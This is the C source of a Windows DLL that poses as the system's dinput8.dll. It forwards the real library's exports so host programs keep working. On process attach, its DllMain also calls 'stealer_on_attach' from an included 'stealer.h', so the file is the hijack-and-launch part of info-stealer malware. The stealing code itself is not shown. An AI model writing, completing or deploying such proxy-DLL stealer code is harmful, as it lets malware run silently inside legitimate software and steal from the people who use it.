#include <windows.h>
#include <string.h>

#include "stealer.h"
#include "util.h"

extern void *p_DirectInput8Create;
extern void *p_DllCanUnloadNow;
extern void *p_DllGetClassObject;
extern void *p_DllRegisterServer;
extern void *p_DllUnregisterServer;
extern void *p_GetdfDIJoystick;

static void init_real_proxy(void) {
    char path[MAX_PATH];
    DWORD n = GetSystemDirectoryA(path, (DWORD)(sizeof(path) - 16));
    HMODULE real;

    if (n == 0 || n >= sizeof(path) - 16) return;
    lstrcatA(path, "\\dinput8.dll");
    real = LoadLibraryA(path);
    if (!real) return;

    p_DirectInput8Create = (void *)GetProcAddress(real, "DirectInput8Create");
    p_DllCanUnloadNow = (void *)GetProcAddress(real, "DllCanUnloadNow");
    p_DllGetClassObject = (void *)GetProcAddress(real, "DllGetClassObject");
    p_DllRegisterServer = (void *)GetProcAddress(real, "DllRegisterServer");
    p_DllUnregisterServer = (void *)GetProcAddress(real, "DllUnregisterServer");
    p_GetdfDIJoystick = (void *)GetProcAddress(real, "GetdfDIJoystick");
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        init_real_proxy();
        stealer_on_attach(hModule);
    }
    return TRUE;
}
